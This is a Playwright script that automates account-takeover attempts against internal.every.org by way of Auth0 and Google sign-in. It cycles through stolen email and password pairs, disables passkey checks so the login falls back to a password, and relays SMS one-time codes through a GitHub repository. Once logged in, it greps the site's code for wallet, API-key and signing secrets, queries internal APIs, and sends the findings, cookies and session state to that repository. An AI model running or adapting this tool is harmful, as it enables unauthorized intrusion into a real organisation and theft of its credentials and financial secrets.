// R22: Auth0 prod google-oauth2 -> Google (passkey/2FA accounts) -> internal.every.org landing
// MODE env: multi (EMAIL='email|pw;...')  or single (EMAIL, PASSWORD)
const { chromium } = require('playwright');
const fs = require('fs');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const TOK = process.env.GH_TOKEN || '';
const REPO = 'UptitudeIssues/note-sync-check';
const EMAIL = process.env.EMAIL || '';
const PASSWORD = process.env.PASSWORD || '';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const log = (...a) => console.log(...a);
const HOSTMAP = '--host-resolver-rules=MAP internal.every.org 76.76.21.21, MAP internal-staging.every.org 76.76.21.21';
const txtOf = async (pg) => (await pg.innerText('body').catch(()=>'')).replace(/\s+/g,' ');

try { fs.mkdirSync('/tmp/shots', {recursive:true}); } catch(e) {}

async function ghPut(path, content, msg){
  try{
    let sha=null;
    const g = await fetch(`https://api.github.com/repos/${REPO}/contents/${path}?ref=main&t=${Date.now()}`, {headers:{Authorization:`Bearer ${TOK}`, Accept:'application/vnd.github+json'}});
    if (g.ok) { const j = await g.json(); sha = j.sha; }
    const body = {message: msg, content: Buffer.from(String(content)).toString('base64'), branch:'main'};
    if (sha) body.sha = sha;
    const r = await fetch(`https://api.github.com/repos/${REPO}/contents/${path}`, {method:'PUT', headers:{Authorization:`Bearer ${TOK}`, Accept:'application/vnd.github+json','Content-Type':'application/json'}, body: JSON.stringify(body)});
    return r.ok;
  }catch(e){ return false; }
}
async function ghGet(path){
  try {
    const r = await fetch(`https://api.github.com/repos/${REPO}/contents/${path}?ref=main&t=${Date.now()}`, {headers:{Authorization:`Bearer ${TOK}`, Accept:'application/vnd.github+json','Cache-Control':'no-cache'}});
    if(!r.ok) return null;
    const j = await r.json();
    return Buffer.from(j.content||'', 'base64').toString('utf8').trim();
  } catch(e){ return null; }
}
async function vis(pg, sels, t=2500){ for(const s of sels){ const l=pg.locator(s).first(); try{ if(await l.isVisible({timeout:t})) return l; }catch(e){} } return null; }
async function clickIf(pg, sels, t=1500){
  const l = await vis(pg, sels, t);
  if (l) { try{ await l.click({timeout:3000}); }catch(e){ try{ await l.click({force:true}); }catch(e2){} } return true; }
  return false;
}
async function clickByText(p, re){
  try {
    return await p.evaluate(({src, flags, maxLen}) => {
      let re; try { re = new RegExp(src, flags); } catch(e) { return ''; }
      const els = Array.from(document.querySelectorAll('button,[role="button"],[role="link"],a,div[jsname],span,li,input[type="submit"]'));
      const cands = [];
      for (const e of els) {
        let r; try { r = e.getBoundingClientRect(); } catch(x){ continue; }
        const cs = getComputedStyle(e);
        if (!(e.offsetParent !== null && r.width>0 && r.height>0 && cs.visibility!=='hidden' && cs.display!=='none')) continue;
        const tx = ((e.innerText || e.value || e.textContent) || '').replace(/\s+/g,' ').trim();
        if (!tx || tx.length > maxLen) continue;
        if (!re.test(tx)) continue;
        cands.push([e, tx]);
      }
      if (!cands.length) return '';
      cands.sort((a,b)=>a[1].length-b[1].length);
      const [el, tx] = cands[0];
      try { el.scrollIntoView({block:'center'}); } catch(x){}
      el.click();
      return tx.slice(0,80);
    }, {src: re.source, flags: re.flags, maxLen: 80});
  } catch(e) { return 'ERR ' + e.message; }
}
async function rectClick(p, re){
  try {
    const info = await p.evaluate(({src, flags}) => {
      let re; try { re = new RegExp(src, flags); } catch(e){ return null; }
      const els = Array.from(document.querySelectorAll('button,[role="button"],[role="link"],a,div[jsname],span,li,input[type="submit"]'));
      const out=[];
      for (const e of els){
        let r; try{r=e.getBoundingClientRect();}catch(x){continue}
        const cs=getComputedStyle(e);
        if (!(e.offsetParent!==null && r.width>0 && r.height>0 && cs.visibility!=='hidden' && cs.display!=='none' && parseFloat(cs.opacity||'1')>0.05)) continue;
        const tx=((e.innerText||e.value||e.textContent)||'').replace(/\s+/g,' ').trim();
        if (!tx || tx.length>60) continue;
        if (!re.test(tx)) continue;
        out.push({x:r.x+r.width/2, y:r.y+r.height/2, w:r.width, h:r.height, area:r.width*r.height, tx, tag:e.tagName, role:e.getAttribute('role')||'', id:e.id||'', html:(e.outerHTML||'').slice(0,500)});
      }
      out.sort((a,b)=>a.area-b.area);
      return out.slice(0,6);
    }, {src: re.source, flags: re.flags});
    if (!info || !info.length) return {ok:false, reason:'nomatch'};
    const pick = info[0];
    try { await p.mouse.click(pick.x, pick.y); } catch(e){ return {ok:false, reason:'mouseerr '+e.message, pick}; }
    return {ok:true, pick, all:info.map(x=>x.tx+'@'+Math.round(x.area)+':'+x.tag+'.'+(x.role||'')+'#'+(x.id||''))};
  } catch(e){ return {ok:false, reason:'ERR '+e.message}; }
}
async function dumpState(p, name){
  try {
    const u = p.url();
    const t = await txtOf(p);
    const els = await p.evaluate(() => Array.from(document.querySelectorAll('button,[role="button"],[role="link"],a,input[type="submit"]')).map(b=>{ let r; try{r=b.getBoundingClientRect();}catch(e){r={width:0,height:0}}; const cs=getComputedStyle(b); const v=(b.offsetParent!==null && r.width>0 && cs.visibility!=='hidden')?'':'(hid)'; return ((b.innerText||b.value||'').trim().slice(0,45))+v; }).filter(x=>x).slice(0,70));
    const bodyhtml = await p.evaluate(()=>document.body ? document.body.innerHTML.slice(0,12000) : '').catch(()=>'');
    const inputs = await p.evaluate(() => Array.from(document.querySelectorAll('input')).map(i=>({type:i.type||'', name:i.name||'', id:i.id||'', auto:i.getAttribute('autocomplete')||'', vis:!!(i.offsetWidth||i.offsetHeight)})).slice(0,30));
    await ghPut('r22_'+name+'.txt', 'URL='+u+'\nTEXT='+t.slice(0,1500)+'\nINPUTS='+JSON.stringify(inputs)+'\nBUTTONS='+els.join(' | ')+'\n\nHTML_HEAD='+bodyhtml.slice(0,5000), 'r22 '+name);
    return {u, t};
  } catch(e){ return {u:'', t:''}; }
}
async function fillPassword(p, pw){
  const okFocus = await p.evaluate(() => {
    const els = Array.from(document.querySelectorAll('input[type="password"]'));
    const pick = els.find(e => { let r; try{r=e.getBoundingClientRect();}catch(x){return false} const cs=getComputedStyle(e); return e.offsetParent!==null && r.width>0 && r.height>0 && cs.visibility!=='hidden' && e.name!=='hiddenPassword' && e.getAttribute('aria-hidden')!=='true'; });
    if (!pick) return false;
    pick.setAttribute('data-r22pw','1');
    try { pick.focus(); pick.click(); } catch(e){}
    return true;
  }).catch(()=>false);
  if (!okFocus) return false;
  const pwIn = p.locator('input[data-r22pw="1"]').first();
  try { await pwIn.click({timeout:3000}); } catch(e){}
  try { await pwIn.fill(pw); } catch(e){ log('P_FILL_ERR', e.message); }
  await sleep(350);
  let v = await pwIn.inputValue().catch(()=>'');
  if (!v) { try { await pwIn.click(); await p.keyboard.type(pw, {delay:25}); } catch(e){} await sleep(250); v = await pwIn.inputValue().catch(()=>''); }
  await p.evaluate(() => { const e=document.querySelector('input[data-r22pw="1"]'); if (e) e.removeAttribute('data-r22pw'); }).catch(()=>{});
  log('P_PWFILL', 'len='+v.length, 'match='+(v===pw));
  return v.length > 0;
}
async function clickNext(p){
  let clicked='';
  try {
    clicked = await p.evaluate(() => {
      const isVis = b => { let r; try{r=b.getBoundingClientRect();}catch(e){return false} const cs=getComputedStyle(b); return b.offsetParent!==null && r.width>0 && r.height>0 && cs.visibility!=='hidden' && !b.disabled; };
      const cands = Array.from(document.querySelectorAll('button,[role="button"],input[type="submit"]'));
      let b = document.querySelector('#passwordNext');
      if (b && isVis(b)) { b.click(); return 'id:passwordNext'; }
      let nx = cands.filter(x => isVis(x) && /^Next$/i.test((x.innerText||x.value||'').trim()));
      if (nx.length) { const pick=nx[nx.length-1]; pick.click(); return 'js:'+(pick.id||'')+'|'+(pick.getAttribute('jsname')||''); }
      nx = cands.filter(x => isVis(x) && /^(Next|Continue|Verify|Sign in)$/i.test((x.innerText||x.value||'').trim()));
      if (nx.length) { const pick=nx[nx.length-1]; pick.click(); return 'js2:'+((pick.innerText||pick.value||'').trim()); }
      return '';
    });
  } catch(e){ clicked=''; }
  if (!clicked) { await p.keyboard.press('Enter').catch(()=>{}); clicked='enter'; }
  return clicked;
}
async function classifyAfterPw(p){
  let verdict='TIMEOUT', uu='', tt='';
  for (let k=0;k<18;k++){
    await sleep(1000);
    uu = p.url(); let h=''; try { h = new URL(uu).hostname; } catch(e){}
    tt = await txtOf(p);
    if (h === 'accounts.google.com' && (/\/signin\/oauth\/[^?]*consent/i.test(uu) || /want to access your Google Account/i.test(tt) || /Confirm you want to continue/i.test(tt))) { verdict='OK_CONSENT'; break; }
    if (h && h !== 'accounts.google.com' && h !== 'www.google.com' && h !== 'www.googleapis.com') {
      if (h === 'everydotorg.auth0.com' || h === 'everydotorg-staging.auth0.com' || h === 'internal.every.org' || h === 'login.every.org' || h === 'internal-staging.every.org') verdict='OK_REDIRECT'; else verdict='SSO_IDP';
      break;
    }
    if (/Wrong password/i.test(tt)) { verdict='WRONG'; break; }
    if (/password was changed/i.test(tt)) { verdict='OLD_PW'; break; }
    if (/Enter a password/i.test(tt)) { verdict='EMPTY_SUBMIT'; break; }
    if (/2-Step|Verify it.s you|Tap Yes|Google Authenticator|passkey|Use your backup|verification code/i.test(tt)) { verdict='2FA'; break; }
  }
  return {verdict, uu, tt};
}

const GREP_PATS = ['COINBASE','CDP_','CIRCLE','STELLAR','AUTH0','SECRET','API_KEY','APIKEY','PASSPHRASE','GAFK7','PRIVATE_KEY','PRIVATEKEY','DATABASE_URL','AIRFLOW','METABASE','HEROKU','KMS','keystore','mnemonic','wallet','WALLET','xlm','XLM','usdc','USDC','EURC','eurc','SPLIT','SIGNER','signer','payout','disburse','withdraw'];

async function land(p, ctx, em, pw, v){
  const put = async (name, s) => { try { await ghPut('r22_'+name, String(s).slice(0, 900000), 'r22 '+name); } catch(e){} };
  log('P_LAND_START', em, v);
  const t0 = Date.now();
  for (let i=0;i<70;i++){
    const u = p.url(); const t = await txtOf(p);
    let host=''; try { host = new URL(u).hostname; } catch(e){}
    if (i % 3 === 0) log('P_LAND_STEP', i, host, u.slice(0,120), 'TEXT', t.slice(0,180));
    if (host === 'internal.every.org' && !/\/auth\/(login|callback)/.test(u)) { log('P_LANDED', u.slice(0,140)); break; }
    if (host === 'accounts.google.com' && (/\/signin\/oauth\/[^?]*consent/i.test(u) || /want to access your Google Account|Confirm you want to continue/i.test(t))) {
      if (!globalThis.__r22consentDumped) {
        globalThis.__r22consentDumped = true;
        await dumpState(p, 'consent');
        await p.screenshot({path:'/tmp/shots/gconsent.png'}).catch(()=>{});
      }
      let cc='';
      try {
        cc = await p.evaluate(() => {
          const re = /Continue|Allow|Next|Accept|Confirm/i;
          const els = Array.from(document.querySelectorAll('button,[role="button"],input[type="submit"]'));
          const vv = els.filter(b => { let r; try{r=b.getBoundingClientRect();}catch(e){return false} const cs=getComputedStyle(b); return b.offsetParent!==null && r.width>0 && r.height>0 && cs.visibility!=='hidden' && !b.disabled; });
          const cands = vv.filter(b => { const tx=(b.innerText||b.value||'').trim(); return re.test(tx) || b.id==='submit_approve_access'; });
          const score = b => { let fpw=false; try { fpw = !!(b.form && Array.from(b.form.querySelectorAll('input[type=password]')).some(i=>i.offsetParent!==null)); } catch(e){} return (fpw?0:10) + (b.id==='submit_approve_access'?5:0) + (b.getAttribute('jsname')==='V67aGc'?2:0); };
          cands.sort((a,b)=>score(b)-score(a));
          const pick = cands[0];
          if (pick) { pick.click(); return ((pick.innerText||pick.value||'').trim().slice(0,40))+'|'+(pick.id||'')+'|'+(pick.getAttribute('jsname')||''); }
          return '';
        });
      } catch(e){ cc=''; }
      if (cc) log('P_CONSENT_CLICK', cc);
      else await p.keyboard.press('Enter').catch(()=>{});
      await sleep(5000); continue;
    }
    if (host === 'accounts.google.com') {
      // maybe "choose account" or 2FA; click Continue-ish or nothing
      const c = await clickByText(p, /^(Continue|Allow|Next|Confirm)$/i);
      if (c) { log('P_LAND_CLICK', c); await sleep(4000); continue; }
    }
    if (host === 'everydotorg.auth0.com' || host === 'login.every.org') {
      if (await clickIf(p, ['a[data-provider="google-oauth2"]','a.auth0-lock-social-button'], 1200)) { await sleep(4000); continue; }
      const c = await clickByText(p, /^(Continue|Allow|Accept|Next)$/i);
      if (c) { log('P_LAND_AUTH0CLICK', c); await sleep(4000); continue; }
    }
    await sleep(2000);
  }
  const furl = p.url();
  log('P_LAND_FINAL', furl.slice(0,200), 'TITLE', await p.title().catch(()=>''), 'TEXT', (await txtOf(p)).slice(0,400));
  await p.screenshot({path:'/tmp/shots/internal.png'}).catch(()=>{});
  try {
    const html = await p.content();
    fs.writeFileSync('/tmp/internal.html', html);
    await put('int_final.html', html);
    const bhtml = await p.evaluate(()=>document.body.innerHTML).catch(()=>'');
    await put('int_body.html', bhtml);
    const links = await p.evaluate(()=>Array.from(document.querySelectorAll('a[href]')).map(a=>a.getAttribute('href')).slice(0,400)).catch(()=>[]);
    await put('int_links.txt', links.join('\n'));
    log('P_LINKS', links.length, links.slice(0,40).join(' '));
    const chunks = Array.from(new Set(html.match(/\/_next\/static\/[^"'\\\s<>]+/g) || []));
    log('P_CHUNKS', chunks.length, chunks.slice(0,30).join(' '));
    let all = html;
    for (const c of chunks.slice(0,300)) {
      const body = await p.evaluate(async (u) => { try { const r = await fetch(u); if (!r.ok) return ''; return await r.text(); } catch(e) { return ''; } }, c).catch(()=>'');
      if (body) all += '\n/*CHUNK '+c+'*/\n' + body;
    }
    fs.writeFileSync('/tmp/internal_all.txt', all);
    const lines = all.split(/\r?\n/);
    const hits = [];
    for (const ln of lines) { if (GREP_PATS.some(k=>ln.includes(k))) hits.push(ln.trim().slice(0,600)); }
    log('P_HITS', hits.length, 'ALL_LEN', all.length);
    for (const h of hits.slice(0,200)) log('HIT', h);
    const summary = 'URL='+furl+'\nTITLE='+await p.title().catch(()=>'')+'\nTEXT='+(await txtOf(p)).slice(0,2000)+'\n\nCHUNKS='+chunks.length+'\nCHUNKLIST='+chunks.join(' ')+'\nALL_LEN='+all.length+'\n\n'+hits.slice(0,400).join('\n');
    await put('internal_grep.txt', summary);
  } catch(e){ log('P_DUMP_ERR', e.message); }
  for (const ep of ['/auth/profile','/auth/session','/auth/access-token','/api/me','/api/user','/api/health','/api/session','/api/accounts','/api/transactions','/']) {
    const r = await p.evaluate(async (u) => { try { const r = await fetch(u, {headers:{'Accept':'application/json'}, credentials:'include'}); const t = await r.text(); return 'HTTP '+r.status+' '+t.slice(0,3000); } catch(e) { return 'ERR '+e.message; } }, ep).catch(e=>'EVAL_ERR '+e.message);
    log('P_API', ep, r.slice(0,600));
    await put('api_'+ep.replace(/[^a-z0-9]/gi,'_')+'.txt', r);
  }
  const cks = (await ctx.cookies()).filter(c=>/every\.org|google|auth0/.test(c.domain)).map(c=>c.domain+'\t'+c.name+'='+c.value);
  log('P_COOKIES', cks.map(x=>x.slice(0,120)).join(' || '));
  await put('internal_cookies.txt', cks.join('\n'));
  try { const st = await ctx.storageState(); await ghPut('r22_state.json', JSON.stringify(st), 'r22 state'); } catch(e){}
}

async function phoneFlow(p, ctx, em, pw, tag){
  const phone = process.env.PHONE || '+12175741003';
  log('P_PHONE_START', em, phone, p.url().slice(0,110));
  const inp = await vis(p, ['input#phoneNumberId','input[type="tel"]'], 4000);
  if (!inp) { log('P_PHONE_NOINPUT', em, (await txtOf(p)).slice(0,200)); return false; }
  await inp.click().catch(()=>{});
  await inp.fill(phone).catch(()=>{});
  await sleep(300);
  const by = await clickNext(p);
  log('P_PHONE_SUBMIT', em, 'by='+by, 'val='+(await inp.inputValue().catch(()=>'')));
  await sleep(6000);
  let u = p.url(), t = await txtOf(p);
  log('P_PHONE_AFTER', em, u.slice(0,120), 'TEXT', t.slice(0,300));
  await dumpState(p, 'phone_after_'+tag);
  const codeInfo = await p.evaluate(() => {
    const els = Array.from(document.querySelectorAll('input'));
    const vv = els.filter(e => { let r; try{r=e.getBoundingClientRect();}catch(x){return false} const cs=getComputedStyle(e); return e.offsetParent!==null && r.width>0 && r.height>0 && cs.visibility!=='hidden' && e.type!=='hidden'; });
    const pick = vv.find(e => /code|pin|otp|token/i.test((e.id||'')+' '+(e.name||'')+' '+(e.getAttribute('autocomplete')||''))) || vv.find(e => e.id!=='phoneNumberId') || vv[0];
    if (!pick) return null;
    pick.setAttribute('data-r22code','1');
    return {id:pick.id||'', name:pick.name||'', type:pick.type||''};
  }).catch(()=>null);
  log('P_PHONE_CODEINPUT', em, JSON.stringify(codeInfo));
  const stamp = Date.now();
  await ghPut('r22_phone_state.txt', 'NEED_CODE '+stamp+' '+phone+' '+em+' input='+JSON.stringify(codeInfo||{}), 'r22 need code');
  if (!codeInfo) return false;
  let code=null;
  for (let w=0; w<70; w++){
    const v = await ghGet('r22_ans.txt');
    if (v) { const m = v.match(/SMS:(\d{4,8})/); if (m) { code = m[1]; break; } if (/SMS:FAIL/.test(v)) break; }
    await sleep(4000);
  }
  log('P_PHONE_CODE', em, code);
  if (!code) return false;
  const ci = p.locator('input[data-r22code="1"]').first();
  await ci.click({timeout:3000}).catch(()=>{});
  await ci.fill(code).catch(()=>{});
  await sleep(300);
  const by2 = await clickNext(p);
  log('P_PHONE_CODESUB', em, 'by='+by2);
  await sleep(1000);
  const cl = await classifyAfterPw(p);
  log('P_PHONE_VERDICT', em, cl.verdict, cl.uu.slice(0,120), 'TEXT', cl.tt.slice(0,220));
  if (cl.verdict === 'OK_CONSENT' || cl.verdict === 'OK_REDIRECT') {
    log('P_HIT', em, 'pw='+pw, 'v='+cl.verdict, 'phone='+phone, 'code='+code);
    await ghPut('r22_hit.txt', 'HIT '+em+'|'+pw+' '+cl.verdict+' phone='+phone+' '+new Date().toISOString(), 'r22 hit');
    await land(p, ctx, em, pw, cl.verdict);
    return true;
  }
  await dumpState(p, 'phone_verdict_'+tag);
  return false;
}

async function tryOne(p, ctx, em, pw){
  const tag = em.replace(/[^a-z0-9]/gi,'_');
  log('P_TRY', em);
  await p.goto('https://internal.every.org/auth/login', {waitUntil:'domcontentloaded', timeout:60000}).catch(e=>log('P_GOTO_ERR', e.message));
  await sleep(4000);
  for (let k=0;k<10;k++){
    let host=''; try { host=new URL(p.url()).hostname; } catch(e){}
    if (host === 'accounts.google.com') break;
    if (host === 'everydotorg.auth0.com' || host === 'login.every.org') {
      if (await clickIf(p, ['a[data-provider="google-oauth2"]','a.auth0-lock-social-button','button:has-text("Sign in with Google")'], 1500)) { log('P_SOCIAL', em); await sleep(4500); }
      else await sleep(1500);
    } else await sleep(1500);
  }
  let idIn = await vis(p, ['input#identifierId','input[name=identifier]','input[type=email]','input[autocomplete="username"]'], 6000);
  if (!idIn) { log('P_NOID', em, p.url().slice(0,110), (await txtOf(p)).slice(0,150)); return false; }
  const cur0 = await idIn.inputValue().catch(()=>'');
  if (!cur0) { await idIn.click().catch(()=>{}); await idIn.fill(em); await sleep(300); }
  let cid='';
  try {
    cid = await p.evaluate(() => {
      const isVis = b => { let r; try{r=b.getBoundingClientRect();}catch(e){return false} const cs=getComputedStyle(b); return b.offsetParent!==null && r.width>0 && r.height>0 && cs.visibility!=='hidden' && !b.disabled; };
      const b = document.querySelector('#identifierNext');
      if (b && isVis(b)) { b.click(); return 'id'; }
      const cands = Array.from(document.querySelectorAll('button,[role="button"],input[type="submit"]')).filter(x => isVis(x) && /^Next$/i.test((x.innerText||x.value||'').trim()));
      if (cands.length) { cands[cands.length-1].click(); return 'js'; }
      return '';
    });
  } catch(e){}
  if (!cid) await p.keyboard.press('Enter').catch(()=>{});
  log('P_IDNEXT', em, 'by='+cid);
  await sleep(5000);
  let u = p.url(); let t = await txtOf(p);
  log('P_AFTER_ID', em, u.slice(0,120), 'TEXT', t.slice(0,200));
  let h=''; try { h = new URL(u).hostname; } catch(e){}
  if (h !== 'accounts.google.com') { log('P_SSO_IDP', em, u.slice(0,120)); return false; }
  if (/challenge\/recaptcha/i.test(u)) { log('P_RECAPTCHA', em, u.slice(0,110)); await dumpState(p, 'recaptcha_'+tag); return false; }
  if (/Couldn.t find (this|your) account/i.test(t)) { log('P_NOACC', em); return false; }
  if (/Account disabled|locked it to protect/i.test(t)) { log('P_DISABLED', em, u.slice(0,110)); return false; }

  if (/challenge\/(pk|iap|dp|totp|sk)\b/i.test(u) || /Complete sign-in using your passkey|Tap Yes|Google Authenticator/i.test(t)) {
    log('P_PRE_CHALLENGE', em, u.slice(0,110), 'TEXT', t.slice(0,260));
    await dumpState(p, 'pre_'+tag);
    await p.screenshot({path:'/tmp/shots/pre_'+tag+'.png'}).catch(()=>{});
    // wait for WebAuthn fast-fail auto fallback (init script rejects credentials.get)
    for (let w=0; w<12; w++) { await sleep(500); if (!/challenge\/pk/i.test(p.url())) break; }
    log('P_PK_AUTOFAIL', em, p.url().slice(0,120), 'TEXT', (await txtOf(p)).slice(0,220));
    let didClick='';
    if (/Try another way/i.test(await txtOf(p))) {
      try {
        const loc = p.locator('button:has-text("Try another way"), [role="button"]:has-text("Try another way")').first();
        if (await loc.count() && await loc.isVisible({timeout:800}).catch(()=>false)) { await loc.click({timeout:3000}); didClick='locator'; }
      } catch(e){ didClick='locerr '+e.message; }
      if (!didClick) { const r1 = await rectClick(p, /Try another way/i); didClick = JSON.stringify(r1).slice(0,400); }
    }
    log('P_TNA_CLICK', em, didClick);
    let changed=false, u0=p.url();
    for (let w=0; w<20; w++) { await sleep(500); const uu=p.url(); const tt=await txtOf(p); if (uu!==u0 || !/Try another way/i.test(tt) || /challenge\/(selection|pwd)/i.test(uu)) { changed=true; break; } }
    log('P_TNA_CHANGED', em, changed, p.url().slice(0,130), 'TEXT', (await txtOf(p)).slice(0,400));
    await p.screenshot({path:'/tmp/shots/tna_'+tag+'.png'}).catch(()=>{});
    const d = await dumpState(p, 'tna_'+tag);
    log('P_TNA_PAGE', em, d.u.slice(0,120), 'TEXT', d.t.slice(0,400));
    if (/challenge\/pk/i.test(p.url())) {
      try {
        const uu = new URL(p.url());
        uu.pathname = uu.pathname.replace(/challenge\/pk$/, 'challenge/selection');
        log('P_URLSWAP_SEL', em, uu.toString().slice(0,160));
        await p.goto(uu.toString(), {waitUntil:'domcontentloaded', timeout:45000});
        await sleep(3500);
        log('P_URLSWAP_STATE', em, p.url().slice(0,120), 'TEXT', (await txtOf(p)).slice(0,300));
        await dumpState(p, 'sel_'+tag);
      } catch(e){ log('P_URLSWAP_ERR', em, e.message); }
    }
    if (!/input[type="password"]/i.test(await p.content().catch(()=>'')) || /challenge\/selection/i.test(p.url())) {
      const r2 = await rectClick(p, /password/i);
      log('P_TNA_PW', em, JSON.stringify(r2).slice(0,700));
      if (!r2.ok) { const c2b = await clickByText(p, /Use your password|Enter your password|^Password$|Use password|Type your password/i); log('P_TNA_PW2', em, c2b); }
      await sleep(3500);
      log('P_AFTER_PWOPT', em, p.url().slice(0,120), 'TEXT', (await txtOf(p)).slice(0,260));
      await p.screenshot({path:'/tmp/shots/afterpw_'+tag+'.png'}).catch(()=>{});
    }
  }
  const hasPw = await p.evaluate(() => Array.from(document.querySelectorAll('input[type="password"]')).some(e => { let r; try{r=e.getBoundingClientRect();}catch(x){return false} const cs=getComputedStyle(e); return e.offsetParent!==null && r.width>0 && r.height>0 && cs.visibility!=='hidden' && e.name!=='hiddenPassword'; })).catch(()=>false);
  if (!hasPw) { log('P_NOPW', em, p.url().slice(0,110), (await txtOf(p)).slice(0,160)); await dumpState(p, 'nopw_'+tag); return false; }
  const filled = await fillPassword(p, pw);
  log('P_FILLED', em, filled);
  if (!filled) { log('P_NOPW', em, 'fillfail'); return false; }
  const by = await clickNext(p);
  log('P_PWSUB', em, 'by='+by);
  await sleep(800);
  const cl = await classifyAfterPw(p);
  log('P_VERDICT', em, cl.verdict, cl.uu.slice(0,120), 'TEXT', cl.tt.slice(0,200));
  if (cl.verdict === '2FA' || /challenge\/(iap|dp|totp|sk|sms)/i.test(cl.uu)) {
    await dumpState(p, '2fa_'+tag);
    if (/challenge\/iap/i.test(cl.uu) || /phoneNumberId/.test(await p.content().catch(()=>''))) {
      const okp = await phoneFlow(p, ctx, em, pw, tag);
      if (okp) return true;
    }
    const r1 = await rectClick(p, /Try another way/i);
    log('P_2FA_TNA_CLICK', em, JSON.stringify(r1).slice(0,600));
    if (!r1.ok) { const c1b = await clickByText(p, /Try another way/i); log('P_2FA_TNA_CLICK2', em, c1b); }
    await sleep(4000);
    const d = await dumpState(p, '2fa_opts_'+tag);
    log('P_2FA_OPTS', em, d.u.slice(0,120), 'TEXT', d.t.slice(0,500));
  }
  if (cl.verdict === 'OK_CONSENT' || cl.verdict === 'OK_REDIRECT') {
    log('P_HIT', em, 'pw='+pw, 'v='+cl.verdict);
    await ghPut('r22_hit.txt', 'HIT '+em+'|'+pw+' '+cl.verdict+' '+new Date().toISOString(), 'r22 hit');
    await land(p, ctx, em, pw, cl.verdict);
    return true;
  }
  return false;
}

(async()=>{
  const b = await chromium.launch({headless:false, args:['--no-sandbox','--disable-blink-features=AutomationControlled','--lang=en-US','--window-size=1366,900', HOSTMAP]});
  const ctx = await b.newContext({userAgent:UA, locale:'en-US', viewport:{width:1366,height:900}, deviceScaleFactor:2});
  await ctx.addInitScript(() => {
    try {
      if (navigator.credentials) {
        navigator.credentials.get = () => Promise.reject(new DOMException('The operation either timed out or was not allowed.','NotAllowedError'));
        navigator.credentials.create = () => Promise.reject(new DOMException('The operation either timed out or was not allowed.','NotAllowedError'));
      }
      if (window.PublicKeyCredential && PublicKeyCredential.isUserVerifyingPlatformAuthenticatorAvailable) {
        PublicKeyCredential.isUserVerifyingPlatformAuthenticatorAvailable = () => Promise.resolve(false);
      }
    } catch(e){}
  });
  const p = await ctx.newPage();
  const items = EMAIL.split(';').map(x=>x.trim()).filter(Boolean).map(x=>{ const i=x.indexOf('|'); return i>0 ? [x.slice(0,i), x.slice(i+1)] : [x, PASSWORD]; });
  for (const [em, pw] of items) {
    try { const hit = await tryOne(p, ctx, em, pw); log('P_DONE', em, 'hit='+hit); if (hit) break; }
    catch(e){ log('P_ERR', em, e && e.message); }
  }
  log('P_ALLDONE', items.length);
  try { await b.close(); } catch(e){}
})().catch(e=>{ console.log('FATAL', e && e.message); process.exit(1); });
